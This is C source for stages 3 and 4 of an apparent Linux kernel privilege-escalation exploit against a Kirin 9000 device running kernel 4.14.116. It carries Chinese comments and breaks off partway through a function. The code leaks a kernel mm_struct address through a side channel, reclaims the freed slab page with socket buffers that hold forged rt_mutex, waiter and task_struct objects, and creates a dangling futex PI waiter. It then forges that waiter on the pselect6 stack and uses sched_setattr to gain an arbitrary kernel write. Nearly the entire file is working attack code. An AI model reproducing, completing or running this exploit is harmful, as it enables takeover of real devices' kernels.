/*
 * stage34.c — NOH-AN01 (Kirin 9000, Linux 4.14.116) 阶段 3 + 4
 *
 *   1) KernelSnitch 侧信道泄漏本进程 mm_struct 地址（同阶段 2）
 *   2) 释放 mm_struct slab 页(order-3) → unix socket 的 skb 分片页(order-3)回收
 *      → 页内放伪造对象：fake_lock / fake_w0 / fake_task / fake_fops / SCRATCH
 *   3) futex PI 两次 requeue 造“悬空 waiter”（4.14: struct rt_mutex_waiter = 0x50 字节）
 *   4) pselect6 栈伪造（4.14 几何，全部从镜像反汇编核对）：
 *        SyS_pselect6 帧 0xa0 → core_sys_select 帧 0x1c0，stack_fds = sp+0x50 = S-0x210
 *        do_futex 里悬空 rt_mutex_waiter = S-0x1d0 = stack_fds + 0x40
 *        nfds=320 → 每张位图 0x28 字节：
 *          in      @ S-0x210 (= waiter-0x40)
 *          out     @ S-0x1e8 (= waiter-0x18) → out[3] = waiter+0x00, out[4] = waiter+0x08
 *          ex      @ S-0x1c0 (= waiter+0x10) → ex[0..4] = waiter+0x10..waiter+0x38
 *          res_in  @ S-0x198 (= waiter+0x38) ← do_select 用 in 位图∩fd就绪 算出
 *                  → 正好写成 waiter->lock / prio / deadline（并且会回写到用户缓冲区可自检）
 *   5) sched_setattr(waiter_tid, SCHED_OTHER, nice 0->1)
 *      → __sched_setscheduler → rt_mutex_adjust_pi → rt_mutex_adjust_prio_chain
 *      → rt_mutex_dequeue → rb_erase_cached(&waiter->tree_entry) → 任意写 8 字节
 *   6) 写目标 = payload 页自身的 SCRATCH 槽（不需要 KASLR slide）：
 *      写成功 → 收包读回看到 *SCRATCH == fake_fops（且 fake_fops+8 被写成 target）
 *
 * 环境变量（可选）：
 *   STAGE34_NO_TRIGGER=1     只跑回收 + futex 链 + 栈伪造 + 清理，不触发 sched_setattr（安全自检）
 *   STAGE34_ABSORB_PAGES=N   order-3 吸收上限（默认 8192）
 *   STAGE34_RECLAIM_WANT=N   回收发送次数（默认 24）
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
#define KERNELSNITCH_IDENTITY_END   0xffffffffc0000000ULL
#include "ks/kernelsnitch.h"

#ifndef __NR_sched_setattr
#define __NR_sched_setattr 274
#endif

/* ===================== 4.14.116 目标参数 ===================== */
#define MM_SZ_414        0x3c0ULL      /* /proc/slabinfo: mm_struct 960B, 34/slab, order 3 */
#define MM_ORDER_414     3
#define ORDER3_SIZE      (4096UL << MM_ORDER_414)   /* 0x8000 */
#define SKB_SEND_SIZE    (ORDER3_SIZE * 2)          /* 0x10000 */
#define SKB_DATA_DELTA   (-0xe80LL)                 /* payload_base = page_base - 0xe80 */
#define KSNITCH_COLLISIONS 8

/* payload 页内偏移（必须落在 [0xe80, 0x8000) 才会进入 skb 的 order-3 分片页） */
#define FOPS_OFF       0x1000UL
#define LOCK_OFF       0x1350UL
#define W0_OFF         0x2220UL
#define SCRATCH_OFF    0x3000UL
#define FAKE_TASK_OFF  0x3200UL

/* struct task_struct (4.14 反汇编实测) */
#define TS_USAGE_OFF          0x28
#define TS_PRIO_OFF           0x130
#define TS_PI_LOCK_OFF        0xa60
#define TS_PI_WAITERS_OFF     0xa80
#define TS_PI_LEFTMOST_OFF    0xa88
#define TS_PI_TOP_TASK_OFF    0xa90
#define TS_PI_BLOCKED_ON_OFF  0xa98

/* struct rt_mutex (4.14: DEBUG_SPINLOCK → wait_lock 0x18 字节) */
#define RTM_WAIT_LOCK     0x00
#define RTM_WAITERS_NODE  0x18
#define RTM_WAITERS_LEFT  0x20
#define RTM_OWNER         0x28
#define SPINLOCK_MAGIC    0xdead4eadU
#define SPINLOCK_OWNER_INIT 0xffffffffffffffffULL

/* struct rt_mutex_waiter (4.14, size 0x50) */
#define WTR_TREE_PC       0x00
#define WTR_TREE_RIGHT    0x08
#define WTR_TREE_LEFT     0x10
#define WTR_PI_TREE_PC    0x18
#define WTR_TASK          0x30
#define WTR_LOCK          0x38
#define WTR_PRIO          0x40
#define WTR_DEADLINE      0x48

/* 伪造 waiter 的 prio：必须 != task->prio(120→121)，且 > fake_w0->prio(100)。
 * 4 个字节都非 0 才方便在 pselect 位图里让相应 fd 就绪（0x01010182：bits 1,7,8,16,24）。 */
#define STAMP_WAITER_PRIO 0x01010182U
#define FAKE_W0_PRIO      100
#define FAKE_TASK_PRIO_X  120

/* 回收 socket */
#define SKB_RECLAIM_PAIRS 8
#define ORDER3_HOLD_PAIRS_MAX 4000

/* pselect 布局 */
#define PSELECT_NFDS 320
#define PSELECT_WORDS 5

/* ===================== 日志（裸 fd，便于挪到高位避免被 dup2 覆盖） ===================== */
static int g_logfd = -1;

static long long now_ms(void) {
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return (long long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}
static long long g_t0_ms;

static void LOG(const char *fmt, ...) {
  char buf[1024], out[1200];
  va_list ap;
  long long el;
  int n;
  va_start(ap, fmt);
  vsnprintf(buf, sizeof(buf), fmt, ap);
  va_end(ap);
  el = now_ms() - g_t0_ms;
  n = snprintf(out, sizeof(out), "[%6lld.%03lld] %s\n", el / 1000, el % 1000, buf);
  if (n > 0) {
    ssize_t w = write(1, out, (size_t)n);
    (void)w;
    if (g_logfd >= 0) {
      w = write(g_logfd, out, (size_t)n);
      fsync(g_logfd);
    }
  }
}

static void log_mm_slabinfo(const char *stage) {
  if (!getenv("STAGE34_SLUB_DIAG")) return;
  int fd = open("/proc/slabinfo", O_RDONLY | O_CLOEXEC);
  if (fd < 0) { LOG("[-] slabinfo %s: open errno=%d", stage, errno); return; }
  static char buf[65536];
  ssize_t n = 0;
  for (;;) {
    ssize_t r = read(fd, buf + n, sizeof(buf) - 1 - (size_t)n);
    if (r <= 0) break;
    n += r;
    if ((size_t)n >= sizeof(buf) - 1) break;
  }
  close(fd);
  if (n <= 0) { LOG("[-] slabinfo %s: read errno=%d", stage, errno); return; }
  buf[n] = 0;
  char *line = strstr(buf, "mm_struct ");
  if (line) {
    char *e = strchr(line, '\n');
    if (e) *e = 0;
    LOG("[*] slabinfo %s: %s", stage, line);
  } else {
    LOG("[-] slabinfo %s: no mm_struct line", stage);
  }
}

static void put64(unsigned char *p, size_t off, uint64_t v) { memcpy(p + off, &v, 8); }
static void put32(unsigned char *p, size_t off, uint32_t v) { memcpy(p + off, &v, 4); }

/* ===================== 泄漏出来的地址 / payload 地址 ===================== */
static uintptr_t page_base;
static uintptr_t payload_base;
static uintptr_t fake_fops;
static uintptr_t fake_lock;
static uintptr_t fake_w0;
static uintptr_t fake_task;
static uintptr_t binwrite_target;

static unsigned char *skb_buf;

/* ===================== 子进程/memfd 工具 ===================== */
static _Atomic int g_clone_fail, g_clone_ok;

static pid_t clone_child(void) {
  pid_t child = (pid_t)syscall(SYS_clone, (unsigned long)SIGCHLD, 0, 0, 0, 0);
  if (child < 0) { atomic_fetch_add(&g_clone_fail, 1); if (atomic_load(&g_clone_fail) <= 3) LOG("[-] clone failed errno=%d", errno); }
  else atomic_fetch_add(&g_clone_ok, 1);
  if (child == 0) {
    prctl(PR_SET_PDEATHSIG, SIGKILL);
    if (getppid() == 1) _exit(0);
    pin_to_core(0);
    for (;;) pause();
  }
  return child;
}

static pid_t clone_leak_child(struct kernelsnitch_shared_state *ks) {
  pid_t child = (pid_t)syscall(SYS_clone, (unsigned long)SIGCHLD, 0, 0, 0, 0);
  if (child == 0) {
    kernelsnitch_find_collisions(ks);
    _exit(0);
  }
  return child;
}

static int open_memfd(pid_t child) {
  char path[64];
  snprintf(path, sizeof(path), "/proc/%d/mem", child);
  return open(path, O_RDONLY | O_CLOEXEC);
}

static void kill_child(pid_t child) {
  if (child <= 0) return;
  kill(child, SIGKILL);
  waitpid(child, NULL, 0);
}

struct mm_ctx {
  size_t mm_cnt;
  pid_t *childs;
  int *memfds;
};

static struct mm_ctx prepare_ctx, spray_ctx, pre_ctx, post_ctx;
static pid_t child_leak;
static int memfd_leak = -1;
static size_t mm_objs_per_slab;

/* ===================== 回收 socket ===================== */
static int reclaim_sv[SKB_RECLAIM_PAIRS][2];
static int order3_hold_sv[ORDER3_HOLD_PAIRS_MAX][2];
static int order3_hold_pairs;
static int order3_hold_inited;

static void order3_hold_end(void) {
  if (!order3_hold_inited) return;
  for (int p = 0; p < order3_hold_pairs; p++) {
    for (int i = 0; i < 2; i++) {
      if (order3_hold_sv[p][i] >= 0) {
        close(order3_hold_sv[p][i]);
        order3_hold_sv[p][i] = -1;
      }
    }
  }
  order3_hold_pairs = 0;
}

static long env_long(const char *name, long defv) {
  const char *e = getenv(name);
  if (!e || !*e) return defv;
  return strtol(e, NULL, 0);
}

static void order3_hold_begin(const struct msghdr *msg) {
  long max_pages = env_long("STAGE34_ABSORB_PAGES", 8192);
  long pages = 0;
  int skbs = 0;
  if (!order3_hold_inited) {
    for (int p = 0; p < ORDER3_HOLD_PAIRS_MAX; p++) {
      order3_hold_sv[p][0] = -1;
      order3_hold_sv[p][1] = -1;
    }
    order3_hold_inited = 1;
  }
  while (order3_hold_pairs < ORDER3_HOLD_PAIRS_MAX && pages < max_pages) {
    int p = order3_hold_pairs;
    if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, order3_hold_sv[p]) != 0)
      break;
    order3_hold_pairs++;
    int sent = 0;
    for (int i = 0; i < 3; i++) {
      if (sendmsg(order3_hold_sv[p][0], msg, MSG_DONTWAIT) <= 0) break;
      sent++;
    }
    if (!sent) {
      close(order3_hold_sv[p][0]);
      close(order3_hold_sv[p][1]);
      order3_hold_sv[p][0] = -1;
      order3_hold_sv[p][1] = -1;
      order3_hold_pairs--;
      break;
    }
    skbs += sent;
    pages += (long)sent * 2;
  }
  LOG("[*] order3 absorb: pairs=%d skbs=%d pages=%ld", order3_hold_pairs, skbs, pages);
}

/* ---- payload 页里的常值哨兵 ---- */
#define CANARY_PARENT_L 0x4545454545454545ULL  /* fake_fops+0x10: 被读来比较，不能等于栈地址 */
#define CANARY_PARENT_PC 0x4343434343434343ULL
#define CANARY_PARENT_R 0x4444444444444444ULL  /* fake_fops+0x08: 写完后变成 target */
#define CANARY_SCRATCH  0x5351525351525351ULL

static void build_payload(uintptr_t base) {
  payload_base = base + (uintptr_t)SKB_DATA_DELTA;
  fake_fops = payload_base + FOPS_OFF;
  fake_lock = payload_base + LOCK_OFF;
  fake_w0 = payload_base + W0_OFF;
  fake_task = payload_base + FAKE_TASK_OFF;
  binwrite_target = payload_base + SCRATCH_OFF;

  memset(skb_buf, 0, SKB_SEND_SIZE);
  for (size_t chunk = 0; chunk < SKB_SEND_SIZE; chunk += ORDER3_SIZE) {
    unsigned char *p = skb_buf + chunk;

    /* ---- fake rt_mutex ---- */
    put32(p, LOCK_OFF + 0x00, 0);                     /* raw_lock = unlocked */
    put32(p, LOCK_OFF + 0x04, SPINLOCK_MAGIC);
    put32(p, LOCK_OFF + 0x08, 0xffffffffU);           /* owner_cpu = -1 */
    put32(p, LOCK_OFF + 0x0c, 0);
    put64(p, LOCK_OFF + 0x10, SPINLOCK_OWNER_INIT);   /* spinlock owner = -1 */
    put64(p, LOCK_OFF + RTM_WAITERS_NODE, fake_w0);
    put64(p, LOCK_OFF + RTM_WAITERS_LEFT, fake_w0);
    put64(p, LOCK_OFF + RTM_OWNER, fake_task | 1);

    /* ---- fake_w0: lock 的 top waiter ---- */
    put64(p, W0_OFF + WTR_TREE_PC, 1);                /* 黑根 */
    put64(p, W0_OFF + WTR_TREE_RIGHT, 0);
    put64(p, W0_OFF + WTR_TREE_LEFT, 0);
    put64(p, W0_OFF + WTR_PI_TREE_PC, 0);
    put64(p, W0_OFF + 0x20, 0);
    put64(p, W0_OFF + 0x28, 0);
    put64(p, W0_OFF + WTR_TASK, fake_task);
    put64(p, W0_OFF + WTR_LOCK, fake_lock);           /* BUG_ON(top_waiter->lock != lock) 用 */
    put32(p, W0_OFF + WTR_PRIO, FAKE_W0_PRIO);
    put32(p, W0_OFF + WTR_PRIO + 4, 0);
    put64(p, W0_OFF + WTR_DEADLINE, 0);

    /* ---- fake task_struct ---- */
    put32(p, FAKE_TASK_OFF + TS_USAGE_OFF, 0x100);
    put32(p, FAKE_TASK_OFF + TS_PRIO_OFF, FAKE_TASK_PRIO_X);
    put32(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x00, 0);
    put32(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x04, SPINLOCK_MAGIC);
    put32(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x08, 0xffffffffU);
    put32(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x0c, 0);
    put64(p, FAKE_TASK_OFF + TS_PI_LOCK_OFF + 0x10, SPINLOCK_OWNER_INIT);
    put64(p, FAKE_TASK_OFF + TS_PI_WAITERS_OFF, 0);
    put64(p, FAKE_TASK_OFF + TS_PI_LEFTMOST_OFF, 0);
    put64(p, FAKE_TASK_OFF + TS_PI_TOP_TASK_OFF, 0);
    put64(p, FAKE_TASK_OFF + TS_PI_BLOCKED_ON_OFF, 0);

    /* ---- fake_fops 区域（oracle: 只当 rb_erase 的 parent 节点） ---- */
    put64(p, FOPS_OFF + 0x00, CANARY_PARENT_PC);
    put64(p, FOPS_OFF + 0x08, CANARY_PARENT_R);
    put64(p, FOPS_OFF + 0x10, CANARY_PARENT_L);

    /* ---- 写目标槽 ---- */
    put64(p, SCRATCH_OFF, CANARY_SCRATCH);
  }
}

/* ===================== 页回收（mm_struct slab → skb 分片页） ===================== */
static int prepare_kernel_page(void) {
  mm_objs_per_slab = ORDER3_SIZE / MM_SZ_414; /* 34 */
  LOG("[*] prepare_kernel_page: mm_objs_per_slab=%zu", mm_objs_per_slab);

  prepare_ctx.mm_cnt = 32 * mm_objs_per_slab;
  prepare_ctx.childs = calloc(prepare_ctx.mm_cnt, sizeof(pid_t));
  prepare_ctx.memfds = calloc(prepare_ctx.mm_cnt, sizeof(int));

  spray_ctx.mm_cnt = (1 + 5) * mm_objs_per_slab;
  spray_ctx.childs = calloc(spray_ctx.mm_cnt, sizeof(pid_t));
  spray_ctx.memfds = calloc(spray_ctx.mm_cnt, sizeof(int));

  pre_ctx.mm_cnt = mm_objs_per_slab - 1;
  pre_ctx.childs = calloc(pre_ctx.mm_cnt, sizeof(pid_t));
  pre_ctx.memfds = calloc(pre_ctx.mm_cnt, sizeof(int));

  post_ctx.mm_cnt = mm_objs_per_slab;
  post_ctx.childs = calloc(post_ctx.mm_cnt, sizeof(pid_t));
  post_ctx.memfds = calloc(post_ctx.mm_cnt, sizeof(int));

  pin_to_core(0);
  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) prepare_ctx.childs[i] = clone_child();
  /* 立即打开 /proc/<pid>/mem 把 mm_struct 钉住（否则 kill 子进程时 mm 就被释放了） */
  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++)
    prepare_ctx.memfds[i] = open_memfd(prepare_ctx.childs[i]);
  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) {
    spray_ctx.childs[i] = clone_child();
    spray_ctx.memfds[i] = open_memfd(spray_ctx.childs[i]);
  }
  LOG("[*] cloned prepare=%zu spray=%zu (memfds pinned)", prepare_ctx.mm_cnt, spray_ctx.mm_cnt);

  int ncpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  struct kernelsnitch_shared_state *ks =
      kernelsnitch_setup(MM_SZ_414, MM_ORDER_414, ncpu, KSNITCH_COLLISIONS, 0, 0);

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) pre_ctx.childs[i] = clone_child();
  child_leak = clone_leak_child(ks);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) post_ctx.childs[i] = clone_child();
  LOG("[*] cloned pre=%zu leak=%d post=%zu (clone ok=%d fail=%d)", pre_ctx.mm_cnt, (int)child_leak, post_ctx.mm_cnt, atomic_load(&g_clone_ok), atomic_load(&g_clone_fail));

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) pre_ctx.memfds[i] = open_memfd(pre_ctx.childs[i]);
  memfd_leak = open_memfd(child_leak);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) post_ctx.memfds[i] = open_memfd(post_ctx.childs[i]);
  if (memfd_leak < 0) { LOG("[-] open /proc/%d/mem failed errno=%d", (int)child_leak, errno); return 0; }
  {
    int bad = 0;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) if (prepare_ctx.memfds[i] < 0) bad++;
    LOG("[*] memfd check prepare: bad=%d", bad);
    bad = 0;
    for (size_t i = 0; i < spray_ctx.mm_cnt; i++) if (spray_ctx.memfds[i] < 0) bad++;
    LOG("[*] memfd check spray: bad=%d", bad);
    bad = 0;
    for (size_t i = 0; i < pre_ctx.mm_cnt; i++) if (pre_ctx.memfds[i] < 0) bad++;
    LOG("[*] memfd check pre: bad=%d", bad);
    bad = 0;
    for (size_t i = 0; i < post_ctx.mm_cnt; i++) if (post_ctx.memfds[i] < 0) bad++;
    LOG("[*] memfd check post: bad=%d", bad);
  }

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) kill_child(pre_ctx.childs[i]);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) kill_child(post_ctx.childs[i]);
  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) kill_child(spray_ctx.childs[i]);
  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    kill_child(prepare_ctx.childs[i]);
    prepare_ctx.childs[i] = -1;
  }
  waitpid(child_leak, NULL, 0);
  LOG("[*] children killed, memfds pinned: pre=%zu leak=1 post=%zu", pre_ctx.mm_cnt, post_ctx.mm_cnt);

  if (!kernelsnitch_found_collisions(ks)) {
    LOG("[-] KernelSnitch collision finding failed state=%d", ks->state);
    return 0;
  }
  LOG("[*] collisions found (%zu), bruteforcing...", ks->collisions);
  kernelsnitch_bruteforce(ks);
  uintptr_t leaked = (uintptr_t)ks->mm_struct;
  if (leaked == (uintptr_t)-1 || !leaked) {
    LOG("[-] KernelSnitch mm_struct leak failed");
    return 0;
  }
  page_base = leaked & ~(uintptr_t)(ORDER3_SIZE - 1);
  LOG("[+] leaked mm_struct=%016zx base=%016zx obj=%zu",
      (size_t)leaked, (size_t)page_base, (size_t)((leaked - page_base) / MM_SZ_414));

  build_payload(page_base);
  LOG("[*] payload_base=%016zx fake_lock=%016zx fake_w0=%016zx fake_task=%016zx fake_fops=%016zx target=%016zx",
      (size_t)payload_base, (size_t)fake_lock, (size_t)fake_w0, (size_t)fake_task,
      (size_t)fake_fops, (size_t)binwrite_target);

  /* ---- 准备回收 socket ---- */
  int sndbuf = 1 << 20;
  for (int p = 0; p < SKB_RECLAIM_PAIRS; p++) {
    if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, reclaim_sv[p]) != 0) {
      LOG("[-] reclaim socketpair failed errno=%d", errno);
      return 0;
    }
    setsockopt(reclaim_sv[p][0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    int fl = fcntl(reclaim_sv[p][1], F_GETFL, 0);
    if (fl >= 0) fcntl(reclaim_sv[p][1], F_SETFL, fl | O_NONBLOCK);
  }
  int pcp_shaping_sv[2];
  if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, pcp_shaping_sv) != 0) {
    LOG("[-] pcp shaping socketpair failed errno=%d", errno);
    return 0;
  }

  struct iovec iov;
  memset(&iov, 0, sizeof(iov));
  iov.iov_base = skb_buf;
  iov.iov_len = SKB_SEND_SIZE;
  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;

  if (sendmsg(pcp_shaping_sv[0], &msg, 0) <= 0)
    LOG("[-] pcp shaping sendmsg failed errno=%d", errno);

  pin_to_core(0);
  sched_yield(); sched_yield(); sched_yield(); sched_yield();

  /* ---- 释放 leak slab 的其它对象 ---- */
  log_mm_slabinfo("A:before-any-close");
  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) { close(pre_ctx.memfds[i]); pre_ctx.memfds[i] = -1; }
  log_mm_slabinfo("B:after-pre-close");
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) { close(post_ctx.memfds[i]); post_ctx.memfds[i] = -1; }
  log_mm_slabinfo("C:after-post-close");
  for (size_t i = 0; i < spray_ctx.mm_cnt; i += mm_objs_per_slab) {
    close(spray_ctx.memfds[i]); spray_ctx.memfds[i] = -1;
  }
  close(pcp_shaping_sv[0]);
  close(pcp_shaping_sv[1]);
  log_mm_slabinfo("D:after-spray-close");

  /* ---- order-0 预填充 ---- */
  {
    size_t len = 16UL << 20;
    unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p != MAP_FAILED) {
      for (size_t off = 0; off < len; off += 4096) p[off] = 0;
      munmap(p, len);
    }
  }

  /* ---- 吸收 order-3 空闲页 ---- */
  order3_hold_begin(&msg);

  /* ---- 关 memfd_leak + drain → leak slab 页回 buddy ---- */
  close(memfd_leak);
  memfd_leak = -1;
  log_mm_slabinfo("E:after-leak-close");

  {
    int diag = 0;
    int di = 0;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i += mm_objs_per_slab) {
      if (prepare_ctx.memfds[i] >= 0) {
        close(prepare_ctx.memfds[i]); prepare_ctx.memfds[i] = -1;
        if (diag) {
          char tag[32];
          snprintf(tag, sizeof(tag), "drain#%d", di);
          log_mm_slabinfo(tag);
        }
        di++;
      }
    }
  }
  log_mm_slabinfo("F:after-drain");

  /* ---- 立刻发 reclaim skb ---- */
  int reclaim_want = (int)env_long("STAGE34_RECLAIM_WANT", SKB_RECLAIM_PAIRS * 3);
  int skb_sent = 0;
  for (int i = 0; i < reclaim_want; i++) {
    int pair = i % SKB_RECLAIM_PAIRS;
    ssize_t sent = sendmsg(reclaim_sv[pair][0], &msg, MSG_DONTWAIT);
    if (sent <= 0) break;
    skb_sent++;
  }
  LOG("[*] reclaim sends=%d/%d (payload page %016zx)", skb_sent, reclaim_want, (size_t)page_base);

  log_mm_slabinfo("after-reclaim-sends");
  order3_hold_end();
  kernelsnitch_cleanup(ks);

  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    if (prepare_ctx.memfds[i] >= 0) { close(prepare_ctx.memfds[i]); prepare_ctx.memfds[i] = -1; }
  }
  return skb_sent > 0;
}

/* ===================== pselect6 栈伪造（4.14） ===================== */
static uint64_t g_ps_in_t[PSELECT_WORDS], g_ps_out_t[PSELECT_WORDS], g_ps_ex_t[PSELECT_WORDS];
static uint64_t g_ps_in_c[PSELECT_WORDS], g_ps_out_c[PSELECT_WORDS], g_ps_ex_c[PSELECT_WORDS];

static void build_pselect_stamp(void) {
  memset(g_ps_in_t, 0, sizeof(g_ps_in_t));
  memset(g_ps_out_t, 0, sizeof(g_ps_out_t));
  memset(g_ps_ex_t, 0, sizeof(g_ps_ex_t));
  /* waiter+0x00 (tree.__rb_parent_color) = 写值；waiter+0x08 (rb_right) = 0 */
  g_ps_out_t[3] = (uint64_t)fake_fops;
  /* waiter+0x10 tree.rb_left = 写目标；+0x18..0x28 pi_tree=0；+0x30 task */
  g_ps_ex_t[0] = (uint64_t)binwrite_target;
  g_ps_ex_t[4] = (uint64_t)fake_task;
  /* in[0]、in[1] 用于“生成” res_in：waiter+0x38=lock, +0x40=prio|pad */
  g_ps_in_t[0] = (uint64_t)fake_lock;
  g_ps_in_t[1] = (uint64_t)STAMP_WAITER_PRIO;
}

/* 把 payload 位图里所有置 1 的 fd 号都 dup2 成 /dev/null（可读），
 * 这样 do_select 会把 in 位图原样变成 res_in → 写进 waiter+0x38..0x50。
 * 同时把还要用的 fd（log、回收 socket）挪到 ≥400 防止被 dup2 覆盖。 */
static int prepare_stamp_fds(void) {
  int need[PSELECT_NFDS];
  memset(need, 0, sizeof(need));
#define MARK_FDS(base, word)                                            \
  do {                                                                  \
    uint64_t _w = (uint64_t)(word);                                     \
    for (int _b = 0; _b < 64; _b++)                                     \
      if ((_w >> _b) & 1ULL) need[(base) + _b] = 1;                     \
  } while (0)
  MARK_FDS(0, g_ps_in_t[0]);
  MARK_FDS(64, g_ps_in_t[1]);
  MARK_FDS(192, fake_fops);
  MARK_FDS(0, binwrite_target);
  MARK_FDS(256, fake_task);
#undef MARK_FDS

  for (int i = 0; i < 4; i++) {
    if (need[i]) { LOG("[-] stamp fd %d (<4) needed; abort", i); return 0; }
  }

  /* 先挪走 log fd */
  if (g_logfd >= 0 && g_logfd < 400) {
    int nfd = fcntl(g_logfd, F_DUPFD_CLOEXEC, 400);
    if (nfd >= 0) { close(g_logfd); g_logfd = nfd; }
  }
  /* 再挪走回收 socket（后面 oracle 收包还要用） */
  for (int p = 0; p < SKB_RECLAIM_PAIRS; p++) {
    for (int i = 0; i < 2; i++) {
      int fd = reclaim_sv[p][i];
      if (fd >= 4 && fd < 400) {
        int nfd = fcntl(fd, F_DUPFD_CLOEXEC, 400);
        if (nfd >= 0) { close(fd); reclaim_sv[p][i] = nfd; }
      }
    }
  }

  int nullfd = open("/dev/null", O_RDONLY | O_CLOEXEC);
  if (nullfd < 0) { LOG("[-] open /dev/null errno=%d", errno); return 0; }
  if (nullfd < 400) {
    int nfd = fcntl(nullfd, F_DUPFD_CLOEXEC, 400);
    if (nfd >= 0) { close(nullfd); nullfd = nfd; }
  }
  int cnt = 0;
  for (int fd = 4; fd < PSELECT_NFDS; fd++) {
    if (!need[fd]) continue;
    if (dup2(nullfd, fd) != fd) {
      LOG("[-] dup2(nullfd=%d -> %d) failed errno=%d", nullfd, fd, errno);
      return 0;
    }
    cnt++;
  }
  LOG("[*] stamp fds ready: dup2 /dev/null onto %d fds (nullfd=%d)", cnt, nullfd);
  return 1;
}

/* ===================== futex PI 悬空 waiter + 触发 ===================== */
static uint32_t f_wait, f_pi_target, f_pi_chain, f_clean;
static _Atomic int g_waiter_tid, g_waiter_ready, g_waiter_waiting, g_owner_started;
static _Atomic int g_owner_release_req, g_owner_released;
static _Atomic int g_stamp_ready, g_scheduled, g_stamp_failed, g_clean_done;
static _Atomic int g_stop_stamp, g_stamp_done;
static _Atomic int g_clean_start, g_clean_ready, g_clean_entered;
static _Atomic int g_wrpi_ret, g_wrpi_errno, g_stamp_loops;
static _Atomic int g_ps_ret, g_ps_errno, g_ps_ok;
static _Atomic long long g_ps_in0, g_ps_in1;
static pthread_t g_clean_thread;

struct local_sched_attr {
  uint32_t size;
  uint32_t sched_policy;
  uint64_t sched_flags;
  int32_t sched_nice;
  uint32_t sched_priority;
  uint64_t sched_runtime;
  uint64_t sched_deadline;
  uint64_t sched_period;
};

static long futex_call(uint32_t *uaddr, int op, uint32_t val, void *timeout,
                       uint32_t *uaddr2, uint32_t val3) {
  return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val3);
}

static void *clean_holder(void *arg) {
  (void)arg;
  pin_to_core(4);
  while (!atomic_load(&g_clean_start)) usleep(500);
  futex_call(&f_clean, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&g_clean_ready, 1);
  while (!atomic_load(&g_clean_entered)) usleep(250);
  usleep(20000);
  futex_call(&f_clean, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  return NULL;
}

static void pi_cleanup_self(void) {
  atomic_store(&g_clean_start, 1);
  while (!atomic_load(&g_clean_ready)) usleep(1000);
  atomic_store(&g_clean_entered, 1);
  futex_call(&f_clean, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  futex_call(&f_clean, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  pthread_join(g_clean_thread, NULL);
  LOG("[*] pi_cleanup_self done (dangling pi_blocked_on nulled)");
}

static long pselect_call(void) {
  memcpy(g_ps_in_c, g_ps_in_t, sizeof(g_ps_in_t));
  memcpy(g_ps_out_c, g_ps_out_t, sizeof(g_ps_out_t));
  memcpy(g_ps_ex_c, g_ps_ex_t, sizeof(g_ps_ex_t));
  return syscall(SYS_pselect6, PSELECT_NFDS, g_ps_in_c, g_ps_out_c, g_ps_ex_c, NULL, NULL);
}

static void *waiter_thread(void *arg) {
  (void)arg;
  pin_to_core(2);
  int tid = (int)syscall(SYS_gettid);
  atomic_store(&g_waiter_tid, tid);

  if (pthread_create(&g_clean_thread, NULL, clean_holder, NULL) != 0) {
    LOG("[-] waiter: pthread_create(clean_holder) failed errno=%d", errno);
    atomic_store(&g_stamp_failed, 1);
    return NULL;
  }

  long r = futex_call(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (r != 0) {
    LOG("[-] waiter: LOCK_PI(chain) ret=%ld errno=%d", r, errno);
    atomic_store(&g_stamp_failed, 1);
    return NULL;
  }
  atomic_store(&g_waiter_ready, 1);
  while (!atomic_load(&g_owner_started)) usleep(500);

  struct timespec now;
  clock_gettime(CLOCK_MONOTONIC, &now);
  struct timespec timeout = {now.tv_sec + 20, now.tv_nsec};
  atomic_store(&g_waiter_waiting, 1);
  errno = 0;
  long wr = futex_call(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
  int we = errno;
  atomic_store(&g_wrpi_ret, (int)wr);
